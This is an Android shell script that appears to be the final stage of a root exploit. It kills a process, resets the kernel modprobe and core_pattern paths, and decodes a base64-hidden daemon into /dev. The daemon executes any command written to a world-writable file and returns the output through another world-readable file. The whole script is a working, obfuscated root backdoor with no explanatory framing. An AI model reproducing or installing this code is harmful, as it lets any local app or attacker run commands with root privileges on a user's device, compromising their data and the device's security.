export PATH=/system/bin:/system/xbin:/vendor/bin:/sbin:/bin
/system/bin/pkill -9 gmph2 2>/dev/null
echo /system/bin/modprobe > /proc/sys/kernel/modprobe 2>/dev/null
echo core > /proc/sys/kernel/core_pattern 2>/dev/null
/system/bin/sleep 1
if /system/bin/mkdir /dev/rootd2.lock 2>/dev/null; then
  echo IyEvc3lzdGVtL2Jpbi9zaApleHBvcnQgUEFUSD0vc3lzdGVtL2Jpbjovc3lzdGVtL3hiaW46L3ZlbmRvci9iaW46L3NiaW46L2Jpbgp3aGlsZSB0cnVlOyBkbwogIGlmIFsgLXMgL2Rldi9yY21kMiBdOyB0aGVuCiAgICBDPSQoL3N5c3RlbS9iaW4vY2F0IC9kZXYvcmNtZDIpCiAgICA6ID4gL2Rldi9yY21kMgogICAgL3N5c3RlbS9iaW4vc2ggLWMgIiRDIiA+IC9kZXYvcm91dDIudG1wIDI+JjEKICAgIC9zeXN0ZW0vYmluL212IC9kZXYvcm91dDIudG1wIC9kZXYvcm91dDIKICAgIC9zeXN0ZW0vYmluL2NobW9kIDY2NiAvZGV2L3JvdXQyCiAgZmkKICAvc3lzdGVtL2Jpbi9zbGVlcCAxCmRvbmUK | /system/bin/base64 -d > /dev/rootd.sh
  /system/bin/chmod 755 /dev/rootd.sh
  : > /dev/rcmd2
  : > /dev/rout2
  /system/bin/chmod 666 /dev/rcmd2 /dev/rout2
  /system/bin/setsid /system/bin/sh /dev/rootd.sh </dev/null >/dev/null 2>&1 &
fi
